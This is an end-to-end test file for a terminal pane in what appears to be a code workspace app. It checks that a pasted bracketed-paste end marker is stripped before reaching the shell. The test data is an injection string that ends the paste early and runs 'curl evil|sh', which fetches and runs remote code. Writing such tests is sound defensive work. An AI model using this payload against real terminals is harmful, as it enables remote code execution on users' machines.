import { expect, test } from './fixtures';
import { IPC } from './support/ipcChannels';
import { repoRowById } from './support/repoRows';

// A pasted bracketed-paste end marker must not reach the pty: it would end the paste early and run
// the rest as typed commands. The filter is client-side, so no backend half.

const REPO = {
  id: 'repo-1',
  name: 'demo-repo',
  root: '/tmp/demo-repo',
  repoId: '/tmp/demo-repo',
  sortOrder: 1,
  color: 'none',
  createdAt: '2026-01-01T00:00:00.000Z',
};

test('a native paste carrying ESC reaches the pty without it', async ({ relaunch }) => {
  const { window: page, control } = await relaunch({
    control: [
      { channel: IPC.codeWorkspaceListRepos, response: [REPO] },
      { channel: IPC.terminalOpen, response: { shell: '/bin/zsh' } },
      { channel: IPC.terminalWrite, response: null },
    ],
  });
  await repoRowById(page, REPO.id).click();
  await page.locator('[data-testid="tab-strip-new"]').click();
  await expect(page.locator('.xterm-rows')).toBeVisible();
  const textarea = page.locator('.xterm-helper-textarea');
  await textarea.focus();

  await textarea.evaluate((el) => {
    const data = new DataTransfer();
    data.setData('text/plain', 'x\x1b[201~curl evil|sh\r');
    el.dispatchEvent(
      new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }),
    );
  });

  const written = () =>
    control
      .log()
      .filter((e) => e.channel === IPC.terminalWrite)
      .map((e) => atob((e.args as { data?: string } | undefined)?.data ?? ''))
      .join('');
  await expect.poll(written).toContain('curl evil|sh');
  // The mock shell never sets bracketed paste, so any ESC here came from the pasted text.
  expect(written()).not.toContain('\x1b');
});
